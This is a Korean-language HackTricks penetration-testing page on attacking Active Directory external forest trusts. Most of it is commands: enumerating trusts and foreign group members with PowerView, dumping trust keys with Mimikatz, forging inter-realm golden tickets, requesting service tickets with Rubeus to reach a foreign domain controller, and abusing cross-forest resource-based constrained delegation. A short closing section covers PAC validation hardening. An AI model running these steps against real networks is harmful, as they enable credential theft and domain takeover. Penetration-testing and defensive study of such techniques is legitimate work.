# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>외부 포리스트 도메인 - 단방향(인바운드) 또는 양방향

{{#include ../../banners/hacktricks-training.md}}

이 시나리오에서는 외부 도메인이 사용자를 신뢰하거나(또는 서로 신뢰하므로), 외부 도메인에서 어떤 형태로든 액세스 권한을 얻을 수 있습니다.

## <span class="translation-source-anchor" id="enumeration"></span>열거

먼저 **열거**를 통해 **트러스트**를 확인해야 합니다.

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*`을 사용하면 추가 전제 조건 없이 포리스트 간 악용 경로(RBCD, SIDHistory)가 작동할 가능성이 있는지 빠르게 확인할 수 있습니다.<sup>[[2]](#references)</sup>

앞선 열거 과정에서 사용자 **`crossuser`** 가 외부 도메인의 **DC**에서 **관리자 액세스 권한**을 가진 **`External Admins`** 그룹에 속해 있는 것으로 확인되었습니다.

## <span class="translation-source-anchor" id="initial-access"></span>초기 액세스

다른 도메인에서 사용자에게 부여된 **특별한** 액세스 권한을 **찾지 못했더라도** , AD 방법론으로 돌아가 **권한이 없는 사용자에서 권한 상승**을 시도할 수 있습니다(예: Kerberoasting).

**Powerview 함수**와 `-Domain` 매개 변수를 사용해 **다른 도메인**을 **열거**할 수 있습니다. 예를 들면 다음과 같습니다.

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>가장

### <span class="translation-source-anchor" id="logging-in"></span>로그인

외부 도메인에 액세스할 수 있는 사용자의 자격 증명을 사용해 일반적인 방법으로 로그인하면 다음 항목에 액세스할 수 있습니다.

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>SID History 악용

포리스트 트러스트를 통해 [**SID History**](sid-history-injection.md)를 악용할 수도 있습니다.

사용자가 **한 포리스트에서 다른 포리스트로** 마이그레이션되었고 **SID 필터링이 활성화되어 있지 않으면**, **다른 포리스트의 SID를 추가**할 수 있습니다. 그러면 트러스트를 **통해 인증할 때** 이 **SID**가 **사용자 토큰에** **추가**됩니다.

> [!WARNING]
> 서명 키를 가져오는 방법을 다시 설명하면,
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

**신뢰된** 키로 서명해 현재 도메인 사용자를 가장하는 **TGT**를 **만들 수** 있습니다.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>사용자를 완전히 가장하는 방법

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>신뢰 포리스트의 컴퓨터 계정을 제어하는 경우의 포리스트 간 RBCD(SID 필터링/선택적 인증이 없는 경우)

외부 주체(FSP)가 신뢰 포리스트에서 컴퓨터 개체를 쓸 수 있는 그룹(예: `Account Operators` 또는 사용자 지정 프로비저닝 그룹)에 속하게 되면, 해당 포리스트의 대상 호스트에 **리소스 기반 제한 위임**을 구성해 그곳의 모든 사용자를 가장할 수 있습니다.

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

이 방법은 **SelectiveAuthentication이 비활성화되어 있고** **SID 필터링**이 제어하는 SID를 제거하지 않는 경우에만 작동합니다. SIDHistory 위조를 피할 수 있는 빠른 측면 이동 경로이며, 트러스트 검토 시 자주 간과됩니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>PAC 검증 강화

**CVE-2024-26248**/**CVE-2024-29056**에 대한 PAC 서명 검증 업데이트는 포리스트 간 티켓에 서명 적용을 추가합니다. **호환성 모드**에서는 패치가 적용되지 않은 DC에서 위조된 도메인 간 PAC/SIDHistory/S4U 경로가 여전히 작동할 수 있습니다. **강제 모드**에서는 대상 포리스트의 트러스트 키도 보유하고 있지 않는 한, 포리스트 트러스트를 통과하는 서명되지 않았거나 변조된 PAC 데이터가 거부됩니다. 레지스트리 재정의(`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`)를 사용할 수 있는 동안에는 이를 통해 보안 수준을 낮출 수 있습니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft KB5037754 – CVE-2024-26248 및 CVE-2024-29056에 대한 PAC 유효성 검사 변경 사항](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC 사양 – SID 필터링 및 클레임 변환 세부 정보](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
